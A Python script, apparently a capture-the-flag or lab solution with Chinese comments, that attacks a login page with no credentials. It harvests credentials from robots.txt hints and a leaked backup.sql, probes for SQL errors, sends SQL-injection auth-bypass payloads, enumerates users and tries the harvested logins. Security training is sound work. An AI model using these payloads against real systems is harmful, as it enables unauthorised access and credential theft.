#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
probe.py —— 零凭据登录页黑盒探测（纯标准库）
==========================================================
模拟真实场景：拿到一个登录框，没有账号、没有密码。按顺序做 5 件事：

  STEP 0  信息收集：看源码注释、robots.txt、备份文件
  STEP 1  报错探测：丢单引号，看后端是否回显数据库错误
  STEP 2  万能密码：用注入绕过登录校验
  STEP 3  用户枚举：对比不同用户名的响应差异
  STEP 4  爆破登录：用收集到的账号密码组合尝试登录

每一步都打印真实的 HTTP 状态码 + 响应片段作为证据。
用法： python3 probe.py [http://127.0.0.1:8765]
"""

import re
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8765"
SEP = "=" * 64


# ---------------------------------------------------------------------------
# 基础工具：GET / POST 登录，返回 (状态码, 响应体文本)
# 用 urllib 标准库，不依赖 requests；超时 5 秒防止卡死
# ---------------------------------------------------------------------------
def http_get(path):
    try:
        with urllib.request.urlopen(BASE + path, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore")


def http_post_login(username, password):
    body = urllib.parse.urlencode(
        {"username": username, "password": password}
    ).encode("utf-8")
    req = urllib.request.Request(BASE + "/login", data=body, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore")


def show(label, status, body, snippet=300):
    # 把响应体拍平成一单行，截前 snippet 个字符打印
    flat = re.sub(r"\s+", " ", body).strip()
    print("  [%s] HTTP %d | %s" % (label, status, flat[:snippet]))


# ---------------------------------------------------------------------------
# STEP 0 信息收集：零凭据时第一件事不是爆破，而是"读"
#   - 首页源码里的 HTML 注释
#   - robots.txt 列出的禁止目录/文件
#   - 备份文件里的账号密码
# ---------------------------------------------------------------------------
def step0_recon():
    print("\n" + SEP)
    print("STEP 0  信息收集：从公开页面里捡线索")
    print(SEP)
    found = []

    status, home = http_get("/")
    show("GET /", status, home)
    for m in re.findall(r"<!--(.*?)-->", home, re.S):
        print("  [comment] " + m.strip())
        found.append(("comment", m.strip()))

    status, robots = http_get("/robots.txt")
    show("GET /robots.txt", status, robots)
    for path in re.findall(r"Disallow:\s*(\S+)", robots):
        print("  [disallow] " + path)
        found.append(("path", path))

    # 顺着 robots 的线索去读备份文件
    status, backup = http_get("/backup.sql")
    if status == 200:
        show("GET /backup.sql", status, backup)
        creds = re.findall(r"INSERT INTO users VALUES\(\d+,'([^']+)','([^']+)'", backup)
        for u, p in creds:
            print("  [cred] %s / %s" % (u, p))
            found.append(("cred", (u, p)))
    return found


# ---------------------------------------------------------------------------
# STEP 1 报错探测：单引号是所有注入测试的起点
#   把用户名设成一个 '，看后端怎么处理 —— 若回显数据库错误，说明 SQL 被拼接
# ---------------------------------------------------------------------------
def step1_error_probe():
    print("\n" + SEP)
    print("STEP 1  报错探测：一个单引号能看出什么")
    print(SEP)
    status, body = http_post_login("'", "x")
    show("username='", status, body)
    if "SQL ERROR" in body or "syntax" in body.lower():
        print("  [+] 数据库错误被回显 -> 存在 SQL 拼接，可注入")
        return True
    print("  [-] 未见明显 SQL 报错")
    return False


# ---------------------------------------------------------------------------
# STEP 2 万能密码：注释掉后面的密码校验
#   SQLite 用 -- 注释；构造 username 使 SQL 变成恒真条件
# ---------------------------------------------------------------------------
def step2_auth_bypass():
    print("\n" + SEP)
    print("STEP 2  万能密码：用注入绕过登录校验")
    print(SEP)
    payloads = [
        ("' OR '1'='1' -- ", "anything"),
        ("admin' -- ", "anything"),
        ("' OR 1=1 -- ", "anything"),
    ]
    for u, p in payloads:
        status, body = http_post_login(u, p)
        show("payload %r" % u, status, body)
        if "FLAG" in body:
            print("  [+] 绕过成功，payload: username=%r" % u)
            print("  [FLAG] " + re.search(r"flag\{[^}]+\}", body).group(0))
            return True
    return False


# ---------------------------------------------------------------------------
# STEP 3 用户枚举：同一个密码，换用户名看响应是否不同
#   「用户不存在」 vs 「密码错误」 —— 差异本身就是信息泄露
# ---------------------------------------------------------------------------
def step3_enum():
    print("\n" + SEP)
    print("STEP 3  用户枚举：响应差异暴露账号是否存在")
    print(SEP)
    probes = ["admin", "guest", "test", "no_such_user_12345"]
    responses = {}
    for u in probes:
        status, body = http_post_login(u, "__definitely_wrong__")
        show("user=%s" % u, status, body)
        responses[u] = body
    existing = [u for u in probes if "密码错误" in responses[u]]
    print("  [+] 存在的账号: " + ", ".join(existing))
    return existing


# ---------------------------------------------------------------------------
# STEP 4 爆破：把 STEP 0 捡到的账号密码交叉尝试
#   真实场景里这里会换成字典；本靶场用泄露的凭据演示"命中即登录"
# ---------------------------------------------------------------------------
def step4_brute(found):
    print("\n" + SEP)
    print("STEP 4  弱口令尝试：用收集到的凭据登录")
    print(SEP)
    creds = [v for k, v in found if k == "cred"]
    if not creds:
        print("  [-] 没收集到凭据，跳过")
        return False
    for u, p in creds:
        status, body = http_post_login(u, p)
        hit = "FLAG" in body
        show("%s/%s" % (u, p), status, body, snippet=120)
        if hit:
            print("  [+] 登录成功: %s / %s" % (u, p))
            print("  [FLAG] " + re.search(r"flag\{[^}]+\}", body).group(0))
            return True
    return False


# ---------------------------------------------------------------------------
# 主流程：按 0->1->2->3->4 顺序执行，任意一条路拿 flag 都算通
# ---------------------------------------------------------------------------
if __name__ == "__main__":
    print(SEP)
    print("零凭据登录页探测  target=%s" % BASE)
    print(SEP)
    found = step0_recon()
    step1_error_probe()
    step2_auth_bypass()
    step3_enum()
    step4_brute(found)
    print("\n" + SEP)
    print("探测结束")
    print(SEP)
